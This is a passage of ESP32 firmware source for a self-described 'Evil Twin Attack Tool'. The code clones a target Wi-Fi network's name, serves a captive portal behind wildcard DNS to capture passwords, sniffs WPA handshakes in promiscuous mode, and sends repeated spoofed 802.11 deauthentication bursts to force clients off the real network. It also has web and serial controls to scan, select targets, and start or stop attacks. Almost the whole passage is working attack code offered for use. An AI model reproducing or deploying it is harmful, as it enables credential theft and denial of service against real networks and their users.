    webServer.on("/verify", handleVerify);
    webServer.onNotFound(handleCaptivePortal);
    webServer.begin();
    Serial.println("✓ Captive portal started on port 80");
    
    // Enable promiscuous mode if deauth is enabled (needed for raw TX)
    if (enable_deauth) {
      esp_wifi_set_channel(_selectedNetwork.ch, WIFI_SECOND_CHAN_NONE);
      delay(50);
      esp_wifi_set_promiscuous(true);
      Serial.println("✓ Promiscuous mode enabled for deauth");
    }
  }
  
  if (enable_deauth) {
    Serial.println("✓ Deauth will start in loop...");
  } else {
    Serial.println("✓ Deauth disabled - Evil Twin only");
  }
  Serial.println();
}

void handleAPIStop() {
  if (!evil_twin_active && !deauth_only_mode) {
    controlServer.send(400, "text/plain", "No attack running!");
    return;
  }
  
  Serial.println("\n>>> STOPPING ATTACK (via Web) <<<");
  
  if (deauth_only_mode) {
    // Stopping deauth-only mode (no network change needed)
    deauth_only_mode = false;
    deauthing_active = false;
    
    // Clean up promiscuous mode
    esp_wifi_set_promiscuous(false);
    
    controlServer.send(200, "text/plain", "Deauth attack stopped!");
    Serial.println("✓ Promiscuous mode disabled");
    Serial.println("✓ Deauth-only attack stopped\n");
  } else {
    // Stopping evil twin mode (need to switch back to control network)
    controlServer.send(200, "text/plain", "Evil Twin stopped! Reconnect to: " + String(CONTROL_SSID) + " (password: " + String(CONTROL_PASSWORD) + ")");
    
    delay(1000); // Give time for response to send
    
    evil_twin_active = false;
    deauthing_active = false;
    
    if (current_mode == MODE_HANDSHAKE) {
      esp_wifi_set_promiscuous(false);
    } else {
      dnsServer.stop();
      webServer.stop();
    }
    
    // Stop everything
    controlServer.stop();
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_OFF);
    delay(500);
    
    // Restart control mode
    WiFi.mode(WIFI_AP_STA);
    delay(200);
    WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
    delay(100);
    WiFi.softAP(CONTROL_SSID, CONTROL_PASSWORD);
    delay(500);
    
    // Restart control server
    controlServer.begin();
    
    Serial.println("✓ Evil Twin stopped");
    Serial.println("✓ Back to control mode: " + String(CONTROL_SSID));
    Serial.print("✓ Control panel: http://");
    Serial.print(WiFi.softAPIP());
    Serial.println(":8080\n");
  }
}

void setup() {
  Serial.begin(115200);
  delay(1000);
  
  Serial.println("\n========================================");
  Serial.println("  ESP32 Evil Twin Attack Tool");
  Serial.println("========================================\n");
  
  WiFi.mode(WIFI_AP_STA);
  WiFi.onEvent(WiFiEvent);
  WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
  WiFi.softAP(CONTROL_SSID, CONTROL_PASSWORD);
  
  Serial.print("Control WiFi: ");
  Serial.println(CONTROL_SSID);
  Serial.print("Password: ");
  Serial.println(CONTROL_PASSWORD);
  Serial.print("Web Interface: http://192.168.4.1:8080\n\n");
  
  // Setup control web server
  controlServer.on("/", handleControlPanel);
  controlServer.on("/api/status", handleAPIStatus);
  controlServer.on("/api/scan", handleAPIScan);
  controlServer.on("/api/select", handleAPISelect);
  controlServer.on("/api/mode", handleAPIMode);
  controlServer.on("/api/start", handleAPIStart);
  controlServer.on("/api/start_deauth", handleAPIDeauthOnly);
  controlServer.on("/api/stop", handleAPIStop);
  controlServer.begin();
  
  Serial.println("✓ Web control interface started on port 8080");
  
  printMenu();
  
  Serial.println("Scanning...");
  performScan();
  
  resetHandshake();
}

void performScan() {
  if (evil_twin_active && current_mode == MODE_HANDSHAKE) {
    esp_wifi_set_promiscuous(false);
  }
  
  int n = WiFi.scanNetworks();
  clearArray();
  
  if (n == 0) {
    Serial.println("No networks found!\n");
  } else {
    Serial.print("Found ");
    Serial.print(n);
    Serial.println(" networks:\n");
    
    networkCount = (n > 16) ? 16 : n;
    
    for (int i = 0; i < networkCount; ++i) {
      _Network network;
      network.ssid = WiFi.SSID(i);
      for (int j = 0; j < 6; j++) {
        network.bssid[j] = WiFi.BSSID(i)[j];
      }
      network.ch = WiFi.channel(i);
      _networks[i] = network;
      
      Serial.printf("%2d | %-25s | CH:%2d | %d dBm\n", 
                    i, network.ssid.c_str(), network.ch, WiFi.RSSI(i));
    }
    Serial.println();
  }
  
  if (evil_twin_active && current_mode == MODE_HANDSHAKE) {
    esp_wifi_set_promiscuous(true);
  }
}

String bytesToStr(const uint8_t* b, uint32_t size) {
  String str;
  for (uint32_t i = 0; i < size; i++) {
    if (b[i] < 0x10) str += '0';
    str += String(b[i], HEX);
    if (i < size - 1) str += ':';
  }
  return str;
}

void processSerialCommand(String command) {
  command.trim();
  String cmd = command;
  cmd.toLowerCase();
  
  if (cmd == "help") {
    printMenu();
  }
  else if (cmd == "scan") {
    performScan();
  }
  else if (cmd == "list") {
    if (networkCount == 0) {
      Serial.println("No networks. Use 'scan' first.\n");
    } else {
      for (int i = 0; i < networkCount; i++) {
        Serial.printf("%2d | %s\n", i, _networks[i].ssid.c_str());
      }
      Serial.println();
    }
  }
  else if (cmd.startsWith("select ")) {
    int index = cmd.substring(7).toInt();
    if (index >= 0 && index < networkCount) {
      _selectedNetwork = _networks[index];
      Serial.print("Selected: ");
      Serial.println(_selectedNetwork.ssid);
      resetHandshake();
    } else {
      Serial.println("Invalid number!\n");
    }
  }
  else if (cmd == "mode handshake") {
    current_mode = MODE_HANDSHAKE;
    Serial.println("Mode: HANDSHAKE CAPTURE\n");
  }
  else if (cmd == "mode portal") {
    current_mode = MODE_CAPTIVE_PORTAL;
    Serial.println("Mode: CAPTIVE PORTAL\n");
  }
  else if (cmd == "start" || cmd.startsWith("start ")) {
    if (_selectedNetwork.ssid == "") {
      Serial.println("Error: Select network first!\n");
      return;
    }
    
    if (evil_twin_active) {
      Serial.println("Already running!\n");
      return;
    }
    
    // Set default password or use custom one
    if (cmd == "start") {
      evil_twin_password = "123456789";  // Default password
    } else {
      evil_twin_password = command.substring(6);
      evil_twin_password.trim();
      
      if (evil_twin_password.length() < 8) {
        Serial.println("Error: Password min 8 chars!\n");
        return;
      }
    }
    
    Serial.println("\n>>> STARTING ATTACK <<<");
    Serial.print("Mode: ");
    Serial.println(current_mode == MODE_HANDSHAKE ? "HANDSHAKE" : "PORTAL");
    Serial.print("Target: ");
    Serial.println(_selectedNetwork.ssid);
    Serial.print("Channel: ");
    Serial.println(_selectedNetwork.ch);
    Serial.print("BSSID: ");
    Serial.println(bytesToStr(_selectedNetwork.bssid, 6));
    Serial.print("Fake AP Password: ");
    Serial.println(evil_twin_password);
    
    evil_twin_active = true;
    deauthing_active = true;
    resetHandshake();
    
    // Stop everything first
    controlServer.stop();
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_OFF);
    delay(500);
    
    // Restart in AP+STA mode
    WiFi.mode(WIFI_AP_STA);
    delay(200);
    
    // Initialize STA interface for deauth
    WiFi.begin("");  // Initialize STA in idle state
    delay(100);
    
    WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
    delay(100);
    
    bool apStarted = WiFi.softAP(_selectedNetwork.ssid.c_str(), evil_twin_password.c_str(), _selectedNetwork.ch, 0, 4);
    
    if (!apStarted) {
      Serial.println("ERROR: Failed to start Evil Twin AP!");
      evil_twin_active = false;
      deauthing_active = false;
      WiFi.mode(WIFI_OFF);
      delay(200);
      WiFi.mode(WIFI_AP_STA);
      delay(200);
      WiFi.softAP(CONTROL_SSID, CONTROL_PASSWORD);
      delay(500);
      controlServer.begin();
      return;
    }
    
    Serial.println("✓ Evil Twin AP started");
    Serial.print("✓ AP IP: ");
    Serial.println(WiFi.softAPIP());
    
    delay(500);
    controlServer.begin();
    
    if (current_mode == MODE_HANDSHAKE) {
      esp_wifi_set_channel(_selectedNetwork.ch, WIFI_SECOND_CHAN_NONE);
      delay(100);
      esp_wifi_set_promiscuous(true);
      esp_wifi_set_promiscuous_rx_cb(&wifi_sniffer_packet_handler);
      Serial.println("✓ Promiscuous mode enabled");
    } else {
      dnsServer.start(DNS_PORT, "*", IPAddress(192, 168, 4, 1));
      webServer.on("/", handleCaptivePortal);
      webServer.on("/verify", handleVerify);
      webServer.onNotFound(handleCaptivePortal);
      webServer.begin();
      Serial.println("✓ Captive portal started");
      
      // Enable promiscuous mode for deauth
      esp_wifi_set_channel(_selectedNetwork.ch, WIFI_SECOND_CHAN_NONE);
      delay(50);
      esp_wifi_set_promiscuous(true);
      Serial.println("✓ Promiscuous mode enabled for deauth");
    }
    
    Serial.println("✓ Deauth active");
    Serial.println("Waiting for victims...\n");
  }
  else if (cmd == "stop") {
    if (!evil_twin_active) {
      Serial.println("Not running!\n");
      return;
    }
    
    Serial.println("Stopping...");
    evil_twin_active = false;
    deauthing_active = false;
    
    if (current_mode == MODE_HANDSHAKE) {
      esp_wifi_set_promiscuous(false);
    } else {
      dnsServer.stop();
      webServer.stop();
    }
    
    controlServer.stop();
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_OFF);
    delay(500);
    
    WiFi.mode(WIFI_AP_STA);
    delay(200);
    WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
    delay(100);
    WiFi.softAP(CONTROL_SSID, CONTROL_PASSWORD);
    delay(500);
    controlServer.begin();
    
    Serial.println("Stopped.\n");
  }
  else if (cmd == "status") {
    printStatus();
  }
  else if (cmd != "") {
    Serial.println("Unknown command.\n");
  }
}

unsigned long now = 0;
unsigned long deauth_now = 0;

void loop() {
  // Handle control server (always running)
  controlServer.handleClient();
  
  if (Serial.available() > 0) {
    String command = Serial.readStringUntil('\n');
    processSerialCommand(command);
  }

  if (current_mode == MODE_CAPTIVE_PORTAL && evil_twin_active) {
    dnsServer.processNextRequest();
    webServer.handleClient();
  }

  if (deauthing_active && millis() - deauth_now >= 1000) {
    Serial.println("\n[Sending Deauth Packets]");
    Serial.print("Target BSSID: ");
    Serial.println(bytesToStr(_selectedNetwork.bssid, 6));
    Serial.print("Channel: ");
    Serial.println(_selectedNetwork.ch);
    
    // Build deauth packet
    uint8_t deauthPacket[26] = {
      0xC0, 0x00,  // Type/Subtype: Deauthentication
      0x00, 0x00,  // Duration
      0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,  // Destination: Broadcast
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // Source: AP BSSID (will be filled)
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID (will be filled)
      0x00, 0x00,  // Sequence number
      0x07, 0x00   // Reason code: Class 3 frame received from nonassociated STA
    };

    // Fill in the target AP's BSSID
    memcpy(&deauthPacket[10], _selectedNetwork.bssid, 6);  // Source
    memcpy(&deauthPacket[16], _selectedNetwork.bssid, 6);  // BSSID
    
    // Send burst of deauth packets using STA interface (CRITICAL FIX!)
    int sent = 0;
    for (int i = 0; i < 10; i++) {
      if (esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, sizeof(deauthPacket), false) == ESP_OK) {
        sent++;
      }
      delayMicroseconds(100);
    }
    
    Serial.print("Sent ");
    Serial.print(sent);
    Serial.println(" deauth packets");
    
    deauth_now = millis();
  }

  if (!evil_twin_active && millis() - now >= 60000) {
    Serial.println("\n[Auto-scan]");
    performScan();
    now = millis();
  }
}
